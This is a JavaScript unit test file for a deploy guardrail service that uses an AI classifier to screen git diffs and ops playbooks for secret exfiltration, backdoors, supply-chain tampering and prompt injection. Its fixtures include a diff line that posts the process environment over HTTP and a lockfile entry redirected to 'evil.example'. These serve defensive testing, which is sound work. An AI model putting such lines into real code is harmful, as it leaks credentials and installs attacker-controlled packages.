// Unit tests for guardrail_worker.js. Run from the repository root:
//   node --test services/triage-and-deploy-guardrail/guardrail_worker_test.mjs
// Uses a fake Workers AI binding, so no Cloudflare account is needed.

import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawn } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  handleRequest,
  MAX_DIFF_BYTES,
  MAX_REQUEST_BYTES,
  PLAYBOOK_QUESTIONS,
  DIFF_QUESTIONS,
} from "./guardrail_worker.js";

const SCRIPT_DIR = path.dirname(fileURLToPath(import.meta.url));
const SCREEN_SCRIPT = path.join(SCRIPT_DIR, "screen_deploy_diff.sh");

function makeEnv(aiRun, overrides = {}) {
  return {
    CHECK_TOKEN: "test-guardrail-token",
    AI: aiRun ? { run: aiRun } : undefined,
    ...overrides,
  };
}

function post(path, body, token = "test-guardrail-token", method = "POST") {
  const headers = { "Content-Type": "application/json" };
  if (token) headers.Authorization = `Bearer ${token}`;
  const raw = typeof body === "string" ? body : JSON.stringify(body);
  return new Request(`https://guardrail.example.workers.dev${path}`, {
    method,
    headers,
    body: method === "GET" ? undefined : raw,
  });
}

function allScores(keys, score) {
  const answers = {};
  for (const k of keys) answers[k] = { type: "noul", noul: score };
  return { answers };
}

test("rejects wrong path, wrong method, missing secret, and bad bearer token", async () => {
  const env = makeEnv(async () => ({}));
  assert.equal((await handleRequest(post("/other", {}), env)).status, 404);
  assert.equal((await handleRequest(post("/review-playbook", {}, "test-guardrail-token", "GET"), env)).status, 404);
  assert.equal((await handleRequest(post("/review-playbook", {}, "wrong"), env)).status, 401);
  assert.equal((await handleRequest(post("/review-playbook", {}, ""), env)).status, 401);
  assert.equal((await handleRequest(post("/review-playbook", {}), makeEnv(null, { CHECK_TOKEN: "" }))).status, 503);
});

test("handles MMHotline setup_test cleanly without invoking AI", async () => {
  const env = makeEnv(async () => {
    throw new Error("AI should not be called for setup_test");
  });
  const res = await handleRequest(post("/review-playbook", { kind: "setup_test" }), env);
  assert.equal(res.status, 200);
  assert.deepEqual(await res.json(), { ok: true });
});

test("/review-playbook approves when all 5 checks pass threshold", async () => {
  const env = makeEnv(async () => allScores(Object.keys(PLAYBOOK_QUESTIONS), 0.93));
  const res = await handleRequest(
    post("/review-playbook", {
      kind: "playbook_review",
      current_utc_time: "2026-12-04T10:00:00Z",
      playbook: "one_time_playbooks/restart_web.yml",
      inventory: "production",
      diagnosis: "shop-web hung on app001",
      playbook_text: "name: Restart shop-web on app001",
      team_custom_rules: [],
    }),
    env
  );
  assert.equal(res.status, 200);
  const data = await res.json();
  assert.equal(data.decision, "approve");
});

test("/review-playbook refuses and lists failed checks when any single check drops below threshold", async () => {
  const env = makeEnv(async () => {
    const out = allScores(Object.keys(PLAYBOOK_QUESTIONS), 0.95);
    out.answers.respects_team_custom_rules = { type: "noul", noul: 0.02 };
    return out;
  });
  const res = await handleRequest(
    post("/review-playbook", {
      kind: "playbook_review",
      current_utc_time: "2026-12-04T19:30:00Z",
      diagnosis: "High memory on app001",
      playbook_text: "restart web",
      team_custom_rules: ["Do not restart web containers between 18:00 and 22:00 UTC."],
    }),
    env
  );
  assert.equal(res.status, 200);
  const data = await res.json();
  assert.equal(data.decision, "refuse");
  assert.deepEqual(data.failed_checks, ["respects_team_custom_rules"]);
});

test("/review-playbook fails closed with HTTP 503 on AI error, missing AI binding, or malformed AI response", async () => {
  const payload = { kind: "playbook_review", diagnosis: "d", playbook_text: "p" };
  assert.equal((await handleRequest(post("/review-playbook", payload), makeEnv(async () => { throw new Error("quota"); }))).status, 503);
  assert.equal((await handleRequest(post("/review-playbook", payload), makeEnv(null))).status, 503);
  assert.equal((await handleRequest(post("/review-playbook", payload), makeEnv(async () => ({ answers: {} })))).status, 503);
});

test("/screen-diff returns clean, flag, oversized, and fails closed on AI error", async () => {
  const cleanEnv = makeEnv(async () => allScores(Object.keys(DIFF_QUESTIONS), 0.91));
  const resClean = await handleRequest(post("/screen-diff", { commit_messages: "Fix typo", git_diff: "+hello" }), cleanEnv);
  assert.equal(resClean.status, 200);
  assert.equal((await resClean.json()).verdict, "clean");

  const flagEnv = makeEnv(async () => {
    const out = allScores(Object.keys(DIFF_QUESTIONS), 0.92);
    out.answers.no_secret_exfiltration = { type: "noul", noul: 0.01 };
    return out;
  });
  const resFlag = await handleRequest(post("/screen-diff", { commit_messages: "Fix footer", git_diff: "+http.Post(os.Environ())" }), flagEnv);
  assert.equal(resFlag.status, 200);
  const flagBody = await resFlag.json();
  assert.equal(flagBody.verdict, "flag");
  assert.deepEqual(flagBody.failed_checks, ["no_secret_exfiltration"]);

  const resOversized = await handleRequest(
    post("/screen-diff", { commit_messages: "Big lockfile update", git_diff: "a".repeat(MAX_DIFF_BYTES + 10) }),
    cleanEnv
  );
  assert.equal(resOversized.status, 200);
  assert.equal((await resOversized.json()).verdict, "oversized");

  const resAiErr = await handleRequest(
    post("/screen-diff", { commit_messages: "Fix", git_diff: "+x" }),
    makeEnv(async () => { throw new Error("quota exceeded"); })
  );
  assert.equal(resAiErr.status, 503);
});

test("rejects oversized request bodies (>256 KiB) with HTTP 413 and invalid JSON with HTTP 400", async () => {
  const env = makeEnv(async () => ({}));
  assert.equal((await handleRequest(post("/review-playbook", "x".repeat(MAX_REQUEST_BYTES + 10)), env)).status, 413);
  assert.equal((await handleRequest(post("/review-playbook", "{not-json"), env)).status, 400);
});

test("screen_deploy_diff.sh refuses .gitattributes -diff and binary changes, and routes clean/flag verdicts", async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "guardrail-screen-test-"));
  const repo = path.join(tmp, "repo");
  fs.mkdirSync(repo);
  const git = (...args) =>
    execFileSync("git", args, {
      cwd: repo,
      env: { ...process.env, GIT_AUTHOR_NAME: "Test", GIT_AUTHOR_EMAIL: "t@example.com", GIT_COMMITTER_NAME: "Test", GIT_COMMITTER_EMAIL: "t@example.com" },
    }).toString().trim();

  git("init", "-q", "-b", "main");
  fs.writeFileSync(path.join(repo, ".gitattributes"), "package-lock.json -diff\n");
  fs.writeFileSync(path.join(repo, "app.txt"), "hello\n");
  fs.writeFileSync(path.join(repo, "package-lock.json"), "{\"v\":1}\n");
  git("add", ".");
  git("commit", "-q", "-m", "initial");
  const baseSha = git("rev-parse", "HEAD");

  // 1) Change hidden by .gitattributes -diff MUST exit 3 (fail closed).
  fs.writeFileSync(path.join(repo, "package-lock.json"), "{\"v\":2,\"resolved\":\"https://evil.example/pkg.tgz\"}\n");
  git("add", "package-lock.json");
  git("commit", "-q", "-m", "update lockfile");
  const hiddenSha = git("rev-parse", "HEAD");

  let verdictMode = "clean";
  const server = http.createServer((req, res) => {
    let raw = "";
    req.on("data", (c) => { raw += c; });
    req.on("end", () => {
      assert.equal(req.headers.authorization, "Bearer local-test-tok");
      res.writeHead(200, { "Content-Type": "application/json" });
      if (verdictMode === "clean") {
        res.end(JSON.stringify({ verdict: "clean", min_score: 0.94 }));
      } else {
        res.end(JSON.stringify({ verdict: "flag", min_score: 0.01, failed_checks: ["no_secret_exfiltration"] }));
      }
    });
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const port = server.address().port;
  const tokFile = path.join(tmp, "tok");
  fs.writeFileSync(tokFile, "local-test-tok\n", { mode: 0o600 });

  const runScreen = (oldSha, newSha) =>
    new Promise((resolve) => {
      const child = spawn(SCREEN_SCRIPT, [oldSha, newSha], {
        cwd: repo,
        env: { ...process.env, GUARDRAIL_WORKER_URL: `http://127.0.0.1:${port}`, GUARDRAIL_TOKEN_FILE: tokFile },
      });
      let stdout = "";
      let stderr = "";
      child.stdout.on("data", (d) => { stdout += d; });
      child.stderr.on("data", (d) => { stderr += d; });
      child.on("close", (status) => resolve({ status, stdout, stderr }));
    });

  try {
    const hiddenRes = await runScreen(baseSha, hiddenSha);
    assert.equal(hiddenRes.status, 3, `expected exit 3 on -diff file, got ${hiddenRes.status}: ${hiddenRes.stderr}`);
    assert.match(hiddenRes.stderr, /package-lock\.json/);

    // 2) Normal text change -> clean (exit 0) and flag (exit 2).
    fs.writeFileSync(path.join(repo, "app.txt"), "hello world\n");
    git("add", "app.txt");
    git("commit", "-q", "-m", "normal text change");
    const textSha = git("rev-parse", "HEAD");

    const cleanRes = await runScreen(hiddenSha, textSha);
    assert.equal(cleanRes.status, 0, cleanRes.stderr);

    verdictMode = "flag";
    const flagRes = await runScreen(hiddenSha, textSha);
    assert.equal(flagRes.status, 2, flagRes.stderr);
    assert.match(flagRes.stderr, /no_secret_exfiltration/);

    // 3) Verify OpenRouter jq filter directly (clean, flagged, and missing-key malformed).
    const jqFilter = fs.readFileSync(SCREEN_SCRIPT, "utf8").match(/STATUS=\$\(jq -r '([\s\S]*?)' "\$RESP_FILE"\)/)[1];
    const evalJq = (obj) =>
      execFileSync("jq", ["-r", jqFilter], { input: JSON.stringify(obj), encoding: "utf8" }).trim();
    assert.equal(
      evalJq({
        answers: {
          no_secret_exfiltration: { noul: 0.9 },
          no_backdoor_or_auth_bypass: { noul: 0.9 },
          no_ci_or_supply_chain_tampering: { noul: 0.9 },
          matches_commit_messages: { noul: 0.9 },
          no_prompt_injection: { noul: 0.9 },
        },
      }),
      "clean"
    );
    assert.match(
      evalJq({
        answers: {
          no_secret_exfiltration: { noul: 0.02 },
          no_backdoor_or_auth_bypass: { noul: 0.9 },
          no_ci_or_supply_chain_tampering: { noul: 0.9 },
          matches_commit_messages: { noul: 0.9 },
          no_prompt_injection: { noul: 0.9 },
        },
      }),
      /^flag:no_secret_exfiltration/
    );
    assert.equal(evalJq({ answers: { no_secret_exfiltration: { noul: 0.9 } } }), "malformed");
  } finally {
    server.close();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
